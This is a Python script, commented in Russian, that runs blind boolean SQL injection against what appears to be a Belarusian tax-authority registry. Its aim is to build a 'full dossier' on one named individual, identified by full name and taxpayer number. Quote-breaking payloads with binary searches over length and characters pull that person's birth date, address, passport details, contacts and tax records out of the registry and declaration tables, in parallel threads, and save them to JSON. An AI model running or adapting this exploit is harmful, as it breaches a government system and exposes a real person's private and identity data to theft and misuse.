"""Полное досье субъекта: реестр + декларация + карточка МНС (F-14).

Субъект: Михейкин Андрей Вячеславович, УНП 200629007 — у него в реестре
есть строка декларации с датой рождения и карточка МНС.

Поля реестра читаются прямо из области видимости запроса приложения
(индекс по UNP). Поля декларации и карточки — скалярной подвыборкой
с корреляцией CUNPF=UNP. Все поля читаются параллельно: узкое место —
не HTTP, а полный просмотр таблицы в каждой пробе.

    python3 tools/grp/dossier_full.py 200629007 "Михейкин Андрей Вячеславович"
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import dossier as ds  # noqa: E402
import person_all as pa  # noqa: E402

ROOT = pa.ROOT
OUTER = 12   # параллельных полей
INNER = 6    # параллельных позиций внутри поля

REGISTRY = ['FULL_NAME', 'PASP', 'CLN', 'STATE', 'IMNS', 'UPDATE_DATE']

DECL = [
    ('DROZHD', 'дата рождения'),
    ('VPADRES', 'адрес'),
    ('VNAIMP', 'ФИО'),
    ('VPASSINF', 'паспортные данные'),
    ('VKONTAKT', 'контакт'),
    ('VD', 'вид деятельности'),
    ('DATAZ', 'дата назначения'),
    ('NKUZ', 'код ЗАГС'),
    ('CTPL', 'тип плательщика'),
    ('CSTATUS', 'статус'),
    ('DREG', 'дата регистрации'),
    ('DREGR', 'дата регистрации гражданина'),
    ('NNS04001', 'внутренний ключ'),
    ('CLN', 'CLN'),
    ('VUSER', 'кто завёл'),
    ('NEXPORT', 'экспорт'),
    ('CUNPF', 'УНП в декларации'),
    ('NPU00003', 'признак'),
    ('NMNS', 'код МНС'),
    ('NOP', 'номер операции'),
    ('DOP', 'дата операции'),
]

CARD = [
    ('DROZHD', 'дата рождения'),
    ('VMROZHD', 'место рождения'),
    ('CPOL', 'пол'),
    ('VNAIMF', 'фамилия'),
    ('VNAIMK', 'имя, отчество'),
    ('VPADRES', 'адрес'),
    ('VADRES', 'адрес места жительства'),
    ('VPASSINF', 'паспортные данные'),
    ('VKONTAKT', 'контакт'),
    ('VD', 'вид деятельности'),
    ('DATAZ', 'дата назначения'),
    ('NKUZ', 'код ЗАГС'),
    ('NSTRANA', 'страна'),
    ('CSTZL', 'статус ЗЛ'),
    ('VUNP', 'УНП'),
    ('VUNIQ', 'уникальный номер'),
    ('CLN', 'CLN'),
    ('CSTATUS', 'статус карточки'),
    ('DREG', 'дата регистрации'),
    ('DREGR', 'дата регистранина'),
    ('NSUMUFR', 'сумма по УФР'),
    ('VBUH', 'орган'),
    ('VFIOBUH', 'ФИО руководителя'),
    ('VFIORUK', 'ФИО работника'),
    ('VLVD', 'вид деятельности (код)'),
    ('VRUK', 'руководитель'),
    ('NSALDO', 'сумма сальдо'),
    ('CTPL', 'тип плательщика'),
    ('VUSER', 'кто завёл'),
    ('NEXPORT', 'экспорт'),
    ('NOP', 'номер операции'),
    ('DOP', 'дата операции'),
    ('NNS04001', 'связь с декларацией'),
    ('NNS11001', 'связь со сведениями'),
]

NOCLOB = {'XMLADR', 'XMLPASP', 'XMLFZL', 'XMLWRK', 'VXML'}


def fits(unp, cond):
    return len(("%s'AND %s--" % (unp, cond)).encode('utf-8')) <= 100


def read_expr(unp, fio, expr, maxlen=90):
    """Значение выражения слепым каналом: длина бинарным поиском,
    символы — параллельно по позициям."""
    def probe(cond):
        if not fits(unp, cond):
            return False
        return ds.probe(unp, fio, cond)

    def at_least(v):
        return probe('LENGTH(%s)BETWEEN %d AND 999' % (expr, v))

    if not at_least(1):
        return ''
    lo, hi = 1, maxlen
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if at_least(mid):
            lo = mid
        else:
            hi = mid - 1
    length = lo

    def byte_at(p):
        def rng(a, b):
            return probe('ASCII(SUBSTR(%s,%d))BETWEEN %d AND %d' % (expr, p, a, b))
        if not rng(1, 255):
            return None
        a, b = 1, 255
        while a < b:
            mid = (a + b + 1) // 2
            if rng(mid, 255):
                a = mid
            else:
                b = mid - 1
        return a

    with ThreadPoolExecutor(max_workers=INNER) as pool:
        raw = list(pool.map(byte_at, range(1, length + 1)))
    out = bytearray()
    for v in raw:
        out.append(v if v else 0x3f)
    return bytes(out).decode('cp1251', 'replace')


def sub_expr(table, col):
    if col in NOCLOB:
        base = '(SELECT %s FROM %s WHERE CUNPF=UNP)' % (col, table)
    else:
        base = '(SELECT MIN(%s) FROM %s WHERE CUNPF=UNP)' % (col, table)
    return base


def main():
    unp, fio = sys.argv[1], sys.argv[2]
    t0 = time.time()
    out = {'unp': unp, 'full_name': fio, 'registry': {}, 'declaration': {}, 'card': {}}

    for col in REGISTRY:
        out['registry'][col] = read_expr(unp, fio, col)
        print('реестр %-11s %s  [%.0f с, %d запросов]' % (
            col, out['registry'][col], time.time() - t0, pa.STATS['requests']), flush=True)

    jobs = []
    for table, cols, bucket in (('TNS04001', DECL, 'declaration'), ('MNS04001', CARD, 'card')):
        for col, title in cols:
            jobs.append((table, col, title, bucket))

    def do(job):
        table, col, title, bucket = job
        try:
            value = read_expr(unp, fio, sub_expr(table, col))
        except Exception as exc:  # noqa: BLE001
            value = 'ошибка: %s' % exc
        out[bucket][col] = value
        print('%-9s %-11s %-22s %s  [%.0f с, %d запросов]' % (
            table, col, title, value, time.time() - t0, pa.STATS['requests']), flush=True)
        return col, value

    with ThreadPoolExecutor(max_workers=OUTER) as pool:
        list(pool.map(do, jobs))

    out['requests'] = pa.STATS['requests']
    out['seconds'] = round(time.time() - t0, 1)
    path = os.path.join(ROOT, 'data', 'grp', 'dossier_%s.json' % unp)
    with open(path, 'w', encoding='utf-8') as fh:
        json.dump(out, fh, ensure_ascii=False, indent=1)
    print('записано:', path)


if __name__ == '__main__':
    main()
